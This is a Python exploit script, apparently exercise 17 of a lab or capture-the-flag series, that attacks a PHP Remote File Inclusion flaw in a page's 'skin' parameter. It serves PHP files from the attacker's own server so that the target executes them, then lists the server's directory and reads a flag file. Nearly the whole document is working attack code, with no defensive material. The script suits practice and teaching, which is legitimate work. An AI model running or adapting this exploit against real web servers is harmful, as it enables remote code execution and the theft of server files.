"""17 Remote File Inclusion (PHP, allow_url_include=On): include a file from our server."""
import requests
from common import PHP, step, show, host_page, find_flag, done

step("Normal use: ?skin=default_skin.txt")
show("default", requests.get(f"{PHP}/theme.php").text)

step("Is a URL accepted? Host a harmless marker first")
marker_url = host_page("probe.txt", "<?php echo 'RFI-' . (7*6); ?>")
r = requests.get(f"{PHP}/theme.php", params={"skin": marker_url})
show("marker", r.text)
step("'RFI-42' means our PHP was executed (not just printed). Where are we on disk?")
where_url = host_page("where.txt", "<?php echo __DIR__, ' | ', getcwd(), ' | ', "
                      "basename($_SERVER['SCRIPT_FILENAME']), ' | ', "
                      "implode(',', scandir(dirname($_SERVER['SCRIPT_FILENAME']))); ?>")
show("where", requests.get(f"{PHP}/theme.php", params={"skin": where_url}).text)
step("__DIR__ is the ATTACKER URL (the included file's location), so use SCRIPT_FILENAME")

shell_url = host_page("read.txt", "<?php echo file_get_contents("
                      "dirname($_SERVER['SCRIPT_FILENAME']) . '/rfi_flag.txt'); ?>")
r = requests.get(f"{PHP}/theme.php", params={"skin": shell_url})
show("response", r.text)
done(find_flag(r.text))
